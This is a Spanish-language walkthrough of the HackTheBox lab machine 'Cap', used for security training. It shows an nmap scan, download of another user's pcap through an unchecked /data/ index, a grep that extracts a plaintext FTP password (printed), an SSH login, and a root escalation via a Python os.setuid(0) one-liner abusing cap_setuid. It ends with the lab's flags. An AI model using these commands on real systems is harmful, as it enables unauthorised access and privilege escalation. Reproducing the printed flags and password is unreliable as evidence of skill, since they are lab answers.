# Lab: Cap (HackTheBox)
## Descripción

Cap es una máquina Linux de dificultad fácil que corre un panel web ("Security Dashboard") sobre Gunicorn en el puerto 80, además de FTP y SSH. El panel permite descargar capturas de tráfico identificadas por un número (/data/0), pero no valida que el usuario solo pueda acceder a sus propias capturas, exponiendo un archivo .pcap anterior que contiene credenciales de otro usuario capturadas en texto plano por FTP. Con esas credenciales se obtiene acceso SSH. Para la escalada de privilegios, el binario /usr/bin/python3.8 tiene asignada la capability cap_setuid sobre el sistema de archivos, lo que permite a cualquier usuario que pueda ejecutarlo ganar privilegios de root invocando setuid(0) desde Python.

## Proof of Concept

1. Escaneo de puertos con nmap. Un primer escaneo rápido confirma FTP (21), SSH (22) y HTTP (80) abiertos,  un segundo escaneo con detección de versión y scripts por defecto identifica vsftpd 3.0.3, OpenSSH 8.2p1 sobre Ubuntu, y un servidor Gunicorn en el 80 que sirve un "Security Dashboard".

Payload usado:

nmap -p- --min-rate=1000 -Pn 10.129.241.47
nmap -p21,22,80 -sC -sV 10.129.241.47

![01](evidence/01.png)

2. Al navegar al panel web se observa un dashboard de seguridad que muestra estadísticas de una captura de red (cantidad de paquetes, paquetes IP, TCP, UDP) correspondiente al recurso /data/0, identificado como perteneciente al usuario Nathan. Se descarga el archivo asociado con el botón "Download".

![02](evidence/02.png)

3. Se confirma la descarga del archivo 0.pcap desde el navegador.

![03](evidence/03.png)

4. Se inspecciona el archivo .pcap descargado buscando credenciales en texto plano, dado que el dashboard no restringe el acceso a capturas de otros usuarios y este índice (0) corresponde a tráfico capturado antes de que existiera autenticación por SSH.

Payload usado:

strings 0.pcap | grep -i -A1 "USER\|PASS"

Esto revela una sesión FTP en texto plano con el usuario nathan y la contraseña Buck3tH4TF0RM3!.

![04](evidence/04.png)

5. Con esas credenciales se intenta el login por SSH, obteniendo acceso exitoso a una shell interactiva.

Payload usado:

ssh nathan@10.129.241.47

![05](evidence/05.png)

6. Se lee la flag de usuario desde el home de nathan.

id
cat ~/user.txt

![06](evidence/06.png)

7. Para la escalada se enumeran las capabilities de Linux asignadas a binarios del sistema. Se encuentra que /usr/bin/python3.8 tiene asignada cap_setuid, lo que permite a ese binario cambiar el UID del proceso sin necesidad de ser root, rompiendo así el aislamiento de privilegios.

Payload usado:

getcap -r / 2>/dev/null

Entre los resultados destaca:

/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip

8. Se abusa de esa capability invocando setuid(0) desde Python antes de lanzar una shell, heredando así privilegios de root en el proceso hijo.

Payload usado:

python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'

9. Se obtiene una shell como root y se lee la flag correspondiente.

id
cat /root/root.txt

![07](evidence/07.png)

User flag: 1c14c7be2c5dd64336a809ba9572e8a4
Root flag: c45d6df838c95947f3c2ca345b8c67a5
